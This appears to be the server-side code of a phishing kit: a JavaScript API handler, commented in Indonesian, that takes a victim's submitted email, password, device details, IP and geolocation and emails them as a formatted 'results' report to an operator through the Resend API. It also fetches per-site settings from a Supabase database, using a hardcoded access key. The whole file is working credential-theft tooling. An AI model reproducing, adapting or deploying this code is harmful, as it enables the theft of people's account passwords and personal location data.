export const config = { api: { bodyParser: true } };

function countryFlag(code){
    if (!code || code.length !== 2) return "";
    const codePoints = code.toUpperCase().split("").map(function(c){ return 127397 + c.charCodeAt(0); });
    return String.fromCodePoint.apply(null, codePoints);
}

export default async function handler(req, res) {
    res.setHeader("Access-Control-Allow-Origin", "*");
    res.setHeader("Access-Control-Allow-Methods", "POST, OPTIONS");
    res.setHeader("Access-Control-Allow-Headers", "Content-Type");

    if (req.method === "OPTIONS") return res.status(200).end();
    if (req.method !== "POST") return res.status(405).json({ error: "Method not allowed" });

    const API_KEY = process.env.RESEND_API_KEY;
    if (!API_KEY) return res.status(500).json({ error: "API_KEY_MISSING" });

    try {
        let d = req.body;
        if (typeof d === "string") d = JSON.parse(d);
        if (!d) return res.status(400).json({ error: "BODY_EMPTY" });

        const WEB_ID = d.web_id || "web_default"; 
        const PLATFORM = d.platform || "Unknown";

        const SUPABASE_URL = "https://djradeolrbjmgoxxbdlj.supabase.co"; 
        const SUPABASE_KEY = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRqcmFkZW9scmJqbWdveHhiZGxqIiwicm9sZSI6ImFub24iLCJpYXQiOjE3OTU1OTA0NDQsImV4cCI6MjExMTE2NjQ0NH0.RvLrul0eFafGUcOn_9ORB8xh3IaP4n1FAsEmqXnrXCA";     
        
        let EMAIL_TUJUAN = "admin@domain.com"; 
        let NAMA_PENGIRIM = "RESS KENZO"; 
        let EMAIL_PENGIRIM = "hasilress@mediafire.my.id"; 

        try {
            const rCfg = await fetch(`${SUPABASE_URL}/rest/v1/web_config?web_id=eq.${WEB_ID}&select=*`, {
                headers: { "apikey": SUPABASE_KEY, "Authorization": `Bearer ${SUPABASE_KEY}` }
            });
            const cfgData = await rCfg.json();
            if (cfgData && cfgData[0]) {
                if (cfgData[0].email_tujuan) EMAIL_TUJUAN = cfgData[0].email_tujuan;
                if (cfgData[0].nama_ress) {
                    let rawNama = cfgData[0].nama_ress.trim();
                    if (rawNama.includes('<')) {
                        let parts = rawNama.split('<');
                        NAMA_PENGIRIM = parts[0].trim();
                        if (parts[1]) {
                            let cleanedEmail = parts[1].replace('>', '').trim();
                            if (cleanedEmail !== "") EMAIL_PENGIRIM = cleanedEmail;
                        }
                    } else { NAMA_PENGIRIM = rawNama; }
                }
            }
        } catch(e) { console.log("Gagal ambil config:", e); }

        if (!NAMA_PENGIRIM || NAMA_PENGIRIM === "") NAMA_PENGIRIM = "RESS KENZO";
        if (!EMAIL_PENGIRIM || EMAIL_PENGIRIM === "") EMAIL_PENGIRIM = "hasilress@mediafire.my.id";

        // DETEKSI NEGARA OTOMATIS BERDASARKAN IP KORBAN
        let negaraKode = d.negaraKode || "ID";
        let dialCode = "+62";
        
        if (d.ip && d.ip !== "-") {
            try {
                const ipRes = await fetch(`https://ipwho.is/${d.ip}`);
                const ipData = await ipRes.json();
                if (ipData.success) {
                    negaraKode = ipData.country_code || "ID";
                    dialCode = ipData.dial || "+62";
                }
            } catch(e) { console.log("Gagal deteksi IP:", e); }
        }

        const flag = countryFlag(negaraKode);
        const subjectEmail = `${flag} ${dialCode} - Hasil Data [${PLATFORM}] | Pemilik (${d.email || "-"})`;

        // UI EMAIL (MIRIP SCREENSHOT)
        const htmlBody = `
        <div style="display:none;max-height:0;overflow:hidden;font-size:1px;line-height:1px;color:#fff">HATI HATI DENGAN WEB YANG MENGATAS NAMAKAN KENZ | IP ${d.ip || "-"}</div>
        <div style="font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Helvetica, Arial, sans-serif; background-color: #0a1128; padding: 30px 15px;">
          <div style="max-width: 600px; margin: 0 auto; background-color: #0a1128; border-radius: 4px; overflow: hidden; border: 1px solid #1e3a8a;">
            
            <!-- HEADER -->
            <div style="background-color: #0a1128; padding: 30px; text-align: center; border-bottom: 2px solid #1e3a8a;">
              <h1 style="margin: 0; font-size: 20px; font-weight: 700; color: #f8fafc;">${NAMA_PENGIRIM} 🔥 Account Info</h1>
            </div>
            
            <!-- SECTION ACCOUNT -->
            <div style="background-color: #112240; padding: 10px 20px; border-left: 4px solid #38bdf8; border-bottom: 1px solid #1e3a8a;">
              <h3 style="margin: 0; font-size: 12px; font-weight: bold; color: #38bdf8; text-transform: uppercase; letter-spacing: 1px;">DETAIL</h3>
            </div>
            <table style="width: 100%; border-collapse: collapse; background-color: #0a192f; color: #cbd5e1; font-size: 14px;">
              <tr>
                <td style="padding: 15px 20px; width: 35%; border-bottom: 1px solid #1e3a8a; border-right: 1px solid #1e3a8a;">Email</td>
                <td style="padding: 15px 20px; border-bottom: 1px solid #1e3a8a;">${d.email || "-"}</td>
              </tr>
              <tr>
                <td style="padding: 15px 20px; width: 35%; border-bottom: 1px solid #1e3a8a; border-right: 1px solid #1e3a8a;">Password</td>
                <td style="padding: 15px 20px; border-bottom: 1px solid #1e3a8a; color: #f87171;">${d.password || "-"}</td>
              </tr>
              <tr>
                <td style="padding: 15px 20px; width: 35%; border-bottom: 1px solid #1e3a8a; border-right: 1px solid #1e3a8a;">Login Via</td>
                <td style="padding: 15px 20px; border-bottom: 1px solid #1e3a8a;">${PLATFORM}</td>
              </tr>
            </table>

            <!-- SECTION DEVICE -->
            <div style="background-color: #112240; padding: 10px 20px; border-left: 4px solid #38bdf8; border-bottom: 1px solid #1e3a8a; border-top: 1px solid #1e3a8a;">
              <h3 style="margin: 0; font-size: 12px; font-weight: bold; color: #38bdf8; text-transform: uppercase; letter-spacing: 1px;">DETAIL DEVICE</h3>
            </div>
            <table style="width: 100%; border-collapse: collapse; background-color: #0a192f; color: #cbd5e1; font-size: 14px;">
              <tr>
                <td style="padding: 15px 20px; width: 35%; border-bottom: 1px solid #1e3a8a; border-right: 1px solid #1e3a8a;">Platform (OS)</td>
                <td style="padding: 15px 20px; border-bottom: 1px solid #1e3a8a;">${d.os || "-"}</td>
              </tr>
              <tr>
                <td style="padding: 15px 20px; width: 35%; border-bottom: 1px solid #1e3a8a; border-right: 1px solid #1e3a8a;">Browser</td>
                <td style="padding: 15px 20px; border-bottom: 1px solid #1e3a8a;">${d.browser || "-"}</td>
              </tr>
            </table>

            <!-- SECTION JARINGAN -->
            <div style="background-color: #112240; padding: 10px 20px; border-left: 4px solid #38bdf8; border-bottom: 1px solid #1e3a8a; border-top: 1px solid #1e3a8a;">
              <h3 style="margin: 0; font-size: 12px; font-weight: bold; color: #38bdf8; text-transform: uppercase; letter-spacing: 1px;">DETAIL JARINGAN</h3>
            </div>
            <table style="width: 100%; border-collapse: collapse; background-color: #0a192f; color: #cbd5e1; font-size: 14px;">
              <tr>
                <td style="padding: 15px 20px; width: 35%; border-bottom: 1px solid #1e3a8a; border-right: 1px solid #1e3a8a;">Negara</td>
                <td style="padding: 15px 20px; border-bottom: 1px solid #1e3a8a;">${d.negara || "-"}</td>
              </tr>
              <tr>
                <td style="padding: 15px 20px; width: 35%; border-bottom: 1px solid #1e3a8a; border-right: 1px solid #1e3a8a;">Wilayah / Kota</td>
                <td style="padding: 15px 20px; border-bottom: 1px solid #1e3a8a;">${d.prov || "-"} (${d.kota || "-"})</td>
              </tr>
              <tr>
                <td style="padding: 15px 20px; width: 35%; border-bottom: 1px solid #1e3a8a; border-right: 1px solid #1e3a8a;">Lat / Long</td>
                <td style="padding: 15px 20px; border-bottom: 1px solid #1e3a8a;">${d.koord || "-"}</td>
              </tr>
              <tr>
                <td style="padding: 15px 20px; width: 35%; border-bottom: 1px solid #1e3a8a; border-right: 1px solid #1e3a8a;">ISP</td>
                <td style="padding: 15px 20px; border-bottom: 1px solid #1e3a8a;">${d.isp || "-"}</td>
              </tr>
              <tr>
                <td style="padding: 15px 20px; width: 35%; border-bottom: 1px solid #1e3a8a; border-right: 1px solid #1e3a8a;">IP Address</td>
                <td style="padding: 15px 20px; border-bottom: 1px solid #1e3a8a;">${d.ip || "-"}</td>
              </tr>
            </table>

            <!-- FOOTER -->
            <div style="background-color: #0a1128; padding: 20px; text-align: center; border-top: 1px solid #1e3a8a;">
              <p style="margin: 0; font-size: 12px; color: #64748b;">Generated by ${NAMA_PENGIRIM} System &bull; ${new Date().getFullYear()}</p>
            </div>
          </div>
        </div>`;

        const response = await fetch("https://api.resend.com/emails", {
            method: "POST",
            headers: { "Authorization": "Bearer " + API_KEY, "Content-Type": "application/json" },
            body: JSON.stringify({
                from: `${NAMA_PENGIRIM} <${EMAIL_PENGIRIM}>`, 
                to: [EMAIL_TUJUAN],
                subject: subjectEmail, 
                html: htmlBody
            })
        });

        const data = await response.json();
        console.log("RESPONSE RESEND:", data);

        if (response.ok) {
            try {
                await fetch(`${SUPABASE_URL}/rest/v1/logs_result`, {
                    method: "POST",
                    headers: { "apikey": SUPABASE_KEY, "Authorization": `Bearer ${SUPABASE_KEY}`, "Content-Type": "application/json" },
                    body: JSON.stringify({ web_id: WEB_ID, created_at: new Date().toISOString() })
                });
            } catch(e) { console.log("Gagal nyatet log:", e); }
        }
        return res.status(response.status).json(data);
    } catch (error) {
        return res.status(500).json({ error: "CATCH_ERROR", message: error.message });
    }
}
